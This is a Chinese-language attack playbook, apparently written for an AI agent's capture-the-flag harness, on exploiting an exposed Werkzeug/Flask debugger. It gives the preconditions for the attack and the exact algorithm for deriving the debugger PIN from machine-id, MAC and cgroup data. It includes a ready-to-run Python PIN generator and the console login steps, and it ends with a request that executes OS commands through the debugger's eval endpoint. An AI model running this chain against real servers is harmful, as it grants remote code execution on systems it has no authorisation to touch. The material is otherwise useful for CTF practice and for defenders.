---
source: "harness 自建（算法按本机 Werkzeug 源码逐行核对；XBOW 032 实测 EVALEX=false）"
version: "1.0"
category: web
---

# Werkzeug 调试器 PIN 与调试页信息泄露

检索词：werkzeug flask debug 调试器 PIN 控制台 EVALEX traceback 源码泄露 /console __wzd cookie machine-id uuid getnode

## 先看这三条，不成立就别走这条路

1. **调试器有没有开**：访问一个不存在的路径，看是不是 Werkzeug 的 "Not Found" 调试页；页里搜 `EVALEX`。
   `EVALEX = false` → 交互式控制台被关掉，**PIN 算出来也没用**（XBOW 032 就是这种，别再算 PIN）。
2. **能不能读到本机文件**：算 PIN 需要 `/etc/machine-id`、`/sys/class/net/<网卡>/address`、`/proc/self/cgroup`。
   没有 LFI / 任意文件读 / 报错带路径，就凑不齐输入，**直接放弃**，别烧预算。
3. **调试页本身常常已经够了**：traceback 会打印**源码行、文件名、局部变量**。
   很多题要的东西（密钥、flag、路由逻辑）就在那一页里，先把 traceback 读完再决定要不要算 PIN。

## PIN 是怎么算的（按 Werkzeug 源码）

`probably_public_bits`（4 个）：

| 位 | 值 | 怎么拿 |
| --- | --- | --- |
| 1 | `getpass.getuser()` | 目标上跑应用的用户，容器里常是 `root` |
| 2 | `app.__module__` | Flask 实例一般是 `flask.app` |
| 3 | `getattr(app, "__name__", type(app).__name__)` | 一般是 `Flask` |
| 4 | `sys.modules[modname].__file__` | `flask/app.py` 的**绝对路径**，不同镜像不一样，traceback 里能看到 |

`private_bits`（2 个）：

- `str(uuid.getnode())`：`/sys/class/net/eth0/address` 的 MAC 转成十进制整数（`int(mac.replace(":",""),16)`）。
- `get_machine_id()`：先读 `/etc/machine-id`（读不到就 `/proc/sys/kernel/random/boot_id`）的首行去空白，
  **再拼上** `/proc/self/cgroup` 首行去空白后**最后一个 `/` 之后**的那段（容器里是容器 id）。

哈希顺序（`hashlib.sha1()`）：依次 `update` 上面 6 个值——**空值跳过**、字符串先 `encode()`；
然后 `update(b"cookiesalt")`；再 `update(b"pinsalt")`；取 `int(hexdigest(),16)` 格式化成 9 位十进制取前 9 位；
按 3 位一组用 `-` 连起来（`123-456-789`）。

## 直接可用的脚本

写进 workspace，用 `sandbox.exec` 跑 `["python3","pin.py", ...]`（6 个参数按上面顺序）：

```python
import hashlib, sys
from itertools import chain

bits = sys.argv[1:7]            # username modname appname modfile mac_decimal machine_id
h = hashlib.sha1()
for bit in chain(bits[:4], bits[4:]):
    if not bit:
        continue
    h.update(bit.encode())
h.update(b"cookiesalt")
h.update(b"pinsalt")
num = f"{int(h.hexdigest(), 16):09d}"[:9]
print("-".join(num[i:i + 3] for i in range(0, 9, 3)))
```

`machine_id` 传**拼接后的整串**（`cat /etc/machine-id` 的内容 + cgroup 尾段，中间不要加换行）。

## 拿到 PIN 之后

控制台地址是 `http://<目标>/console`，先 `GET` 拿 `__wzd<h20位>` cookie，
再 POST `/console` 带上 `__wzd...` cookie 与 `pin=<PIN>`，之后就能在 `__debugger__` 的 eval 接口里执行 Python：

```
GET /console?__debugger__=yes&cmd=__import__('os').popen('id').read()&frm=0&s=<secret>
```

`secret` 在调试页 HTML 里（`SECRET = "..."`）。

## 判据

- 带 PIN 的请求返回 `200` 且响应里出现命令输出 → 成功；返回 `400`/`Invalid PIN` → 输入有错。
- **同一个 PIN 算错时页面不会告诉你错在哪一位**：按"用户名 / 模块名 / app 名 / 路径 / MAC / machine-id"逐个换，
  每次只换一个，别一次全改。
